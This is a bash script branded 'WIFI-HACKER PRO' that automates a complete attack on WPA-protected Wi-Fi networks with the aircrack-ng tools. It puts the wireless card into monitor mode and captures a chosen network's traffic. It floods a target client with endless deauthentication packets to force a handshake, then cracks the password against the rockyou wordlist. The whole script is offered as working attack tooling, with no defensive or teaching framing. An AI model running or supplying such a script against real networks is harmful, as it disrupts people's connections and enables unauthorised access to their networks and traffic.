#!/bin/bash
clear
echo "========================================================================"
echo "       WIFI-HACKER PRO - Developed by AKSHAR PATEL aka PROMETHEUS07     "
echo "           Follow me on GitHub: @Pr0m3theus07               "
echo "========================================================================"
sleep 2
airmon-ng check kill
airmon-ng start wlan0
timeout --foreground 10s airodump-ng wlan0mon
echo""
echo "---------------------TIME FOR REAL HACKING-------------------------------"
echo""
read -p "enter the bssid: " bssid
read -p "enter the output file name whatever you like to name: " output_file
read -p "enter the channel number: " c

timeout --foreground 20s airodump-ng --bssid "$bssid" -w "$output_file" -c "$c" wlan0mon
sleep 1
echo ""
read -p "enter the target bssid : " tbssid
echo ""
echo "Moving to the new terminal"
sleep 2
gnome-terminal -- bash -c "airodump-ng --bssid '${bssid}' -w '${output_file}' -c '${c}' wlan0mon"

gnome-terminal -- bash -c "aireplay-ng --deauth 0 -a '$bssid' -c '$tbssid' wlan0mon"


echo "-------------------------------------------------------"
echo "!!! WAIT !!!"
echo "Look at the other terminal window."
echo "Once you see 'WPA Handshake: $bssid' at the top right,"
read -p "Press [Enter] here to start cracking..."
echo "-------------------------------------------------------"
gnome-terminal -- bash -c "aircrack-ng '${output_file}-01.cap' -w /usr/share/wordlists/rockyou.txt; exec bash"

gnome-terminal -- bash -c "aircrack-ng '${output_file}-02.cap' -w /usr/share/wordlists/rockyou.txt; exec bash"
